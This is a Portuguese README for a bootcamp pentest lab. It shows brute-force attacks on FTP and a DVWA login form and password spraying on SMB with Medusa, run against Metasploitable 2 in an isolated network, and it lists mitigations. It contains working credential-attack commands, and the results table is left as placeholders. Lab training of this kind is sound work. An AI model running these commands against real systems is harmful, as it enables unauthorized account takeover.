# 🔐 Ataques de Força Bruta com Medusa em Ambiente Controlado (Kali Linux)

> Projeto desenvolvido como desafio prático da trilha de **Segurança da Informação / Pentest** da [DIO](https://www.dio.me/).
> Objetivo: simular ataques de força bruta (FTP, Web e SMB) em ambientes intencionalmente vulneráveis, documentando o processo técnico e as respectivas medidas de mitigação.

⚠️ **Aviso legal**: todos os testes aqui descritos foram realizados **exclusivamente em laboratório isolado (rede host-only)**, utilizando máquinas virtuais vulneráveis por design (Metasploitable 2 e DVWA). Nunca execute técnicas de força bruta contra sistemas de terceiros ou sem autorização explícita — isso é crime (Lei 12.737/2012 e Marco Civil da Internet, no Brasil).

---

## 📑 Sumário

- [Objetivo](#-objetivo)
- [Ambiente de Laboratório](#-ambiente-de-laboratório)
- [Topologia de Rede](#-topologia-de-rede)
- [Ferramentas Utilizadas](#-ferramentas-utilizadas)
- [Fase 1 — Reconhecimento](#-fase-1--reconhecimento)
- [Fase 2 — Força Bruta em FTP](#-fase-2--força-bruta-em-ftp)
- [Fase 3 — Automação de Login na DVWA](#-fase-3--automação-de-login-na-dvwa-web)
- [Fase 4 — Password Spraying em SMB](#-fase-4--password-spraying-em-smb)
- [Resultados](#-resultados)
- [Medidas de Mitigação](#-medidas-de-mitigação)
- [Aprendizados](#-aprendizados)
- [Estrutura do Repositório](#-estrutura-do-repositório)
- [Referências](#-referências)

---

## 🎯 Objetivo

Compreender na prática como funcionam ataques de força bruta e password spraying contra diferentes serviços (FTP, HTTP e SMB), utilizando o **Medusa** no **Kali Linux**, e propor contramedidas realistas para cada cenário.

## 🖥️ Ambiente de Laboratório

| Máquina | Função | IP (exemplo) |
|---|---|---|
| Kali Linux | Máquina atacante | 192.168.56.10 |
| Metasploitable 2 | Alvo (FTP, SMB) | 192.168.56.20 |
| DVWA (pode rodar dentro da própria Metasploitable2 ou em VM separada) | Alvo (Web) | 192.168.56.20 ou .30 |

- Hypervisor: **VirtualBox**
- Modo de rede: **Host-only Adapter** (isola o laboratório da internet e da rede local real)
- Nível de segurança da DVWA configurado como **low** para fins didáticos

## 🌐 Topologia de Rede

```
                 ┌─────────────────────────┐
                 │   Rede Host-Only         │
                 │   192.168.56.0/24        │
                 └─────────────────────────┘
                     │               │
         ┌───────────┴───┐   ┌───────┴───────────┐
         │  Kali Linux    │   │  Metasploitable 2  │
         │ 192.168.56.10  │   │  192.168.56.20      │
         │ (Atacante)     │   │ (FTP / SMB / DVWA)  │
         └────────────────┘   └─────────────────────┘
```

## 🛠️ Ferramentas Utilizadas

- **Kali Linux** — distribuição para testes de segurança
- **Medusa** — força bruta paralela (FTP, SMB, HTTP-FORM etc.)
- **Nmap** — varredura e identificação de serviços
- **enum4linux** — enumeração de usuários SMB
- **DVWA** (Damn Vulnerable Web Application) — alvo web vulnerável
- **Metasploitable 2** — VM alvo com múltiplos serviços vulneráveis

---

## 🔎 Fase 1 — Reconhecimento

Antes de qualquer ataque, mapeamos os serviços ativos no alvo:

```bash
nmap -sV -p- 192.168.56.20
```

Serviços relevantes identificados: `21/tcp (FTP)`, `139,445/tcp (SMB)`, `80/tcp (HTTP - DVWA)`.

---

## 🔑 Fase 2 — Força Bruta em FTP

```bash
medusa -h 192.168.56.20 -U wordlists/users.txt -P wordlists/passwords.txt -M ftp -t 4
```

Parâmetros:
- `-h` host alvo
- `-U` / `-P` arquivos de usuários e senhas
- `-M ftp` módulo do serviço
- `-t 4` número de threads paralelas (evitar valores muito altos para não derrubar o serviço)

➡️ Resultado documentado em [`docs/resultados-ftp.md`](docs/resultados-ftp.md) com prints em `/images`.

---

## 🌐 Fase 3 — Automação de Login na DVWA (Web)

Para formulários web, o módulo `http-form` do Medusa precisa dos parâmetros exatos do POST (capturados via Burp Suite ou DevTools do navegador):

```bash
medusa -h 192.168.56.20 -U wordlists/users.txt -P wordlists/passwords.txt \
  -M http -m FORM:/dvwa/login.php \
  -m DENY-SIGNAL:"login failed" \
  -T 10
```

> Dica: capture a requisição de login real da DVWA primeiro (nome dos campos `username`, `password`, `Login`, e o token CSRF, se o nível de segurança exigir) e ajuste a string do módulo HTTP conforme a sintaxe da versão do Medusa instalada (`man medusa` / `medusa -d` para listar módulos disponíveis).

---

## 🗂️ Fase 4 — Password Spraying em SMB

**1. Enumeração de usuários:**

```bash
enum4linux -U 192.168.56.20
```

**2. Password spraying (uma senha comum testada contra vários usuários, reduzindo risco de lockout):**

```bash
medusa -h 192.168.56.20 -U wordlists/users.txt -p 'Senha123' -M smbnt -t 2
```

---

## 📊 Resultados

| Serviço | Credencial encontrada | Tempo aproximado | Observações |
|---|---|---|---|
| FTP | _preencher_ | _preencher_ | Sem bloqueio de tentativas |
| DVWA | _preencher_ | _preencher_ | Nível de segurança "low" |
| SMB | _preencher_ | _preencher_ | Usuários enumerados via enum4linux |

*(preencha com as evidências reais do seu laboratório, com prints em `/images`)*

---

## 🛡️ Medidas de Mitigação

- **Bloqueio de conta** após N tentativas falhas (ex.: fail2ban para FTP/SSH)
- **Rate limiting / CAPTCHA** em formulários web de login
- **Autenticação multifator (MFA)**
- **Política de senhas fortes** e banimento de senhas comuns (dictionary check)
- **Desabilitar contas/serviços não utilizados** (ex.: FTP anônimo)
- **Monitoramento e alertas** (SIEM) para múltiplas tentativas de login
- **Segmentação de rede** e acesso restrito a serviços administrativos (SMB, FTP) apenas via VPN

---

## 🧠 Aprendizados

- Como o Medusa realiza tentativas paralelas e como seus módulos variam por serviço (FTP, HTTP-FORM, SMB)
- A importância de configurar corretamente o módulo `http-form` para não gerar falsos positivos/negativos
- Diferença entre força bruta tradicional e password spraying (e por que o segundo é mais furtivo)
- Como pequenas más práticas (sem bloqueio de tentativas, senhas fracas, FTP anônimo) tornam um ambiente extremamente vulnerável

---

## 📁 Estrutura do Repositório

```
bruteforce-lab/
├── README.md
├── wordlists/
│   ├── users.txt
│   └── passwords.txt
├── scripts/
│   ├── scan_nmap.sh
│   ├── bruteforce_ftp.sh
│   ├── bruteforce_dvwa.sh
│   └── password_spray_smb.sh
├── docs/
│   └── mitigacoes.md
└── images/
    └── (capturas de tela das evidências)
```

## 📚 Referências

- [Kali Linux – Site Oficial](https://www.kali.org/)
- [DVWA – Damn Vulnerable Web Application](http://www.dvwa.co.uk/)
- [Medusa – Documentação](http://www.foofus.net/jmk/medusa/medusa.html)
- [Nmap – Manual Oficial](https://nmap.org/book/)

---

**Autor:** George
**Trilha:** Bootcamp DIO — Segurança da Informação / Pentest
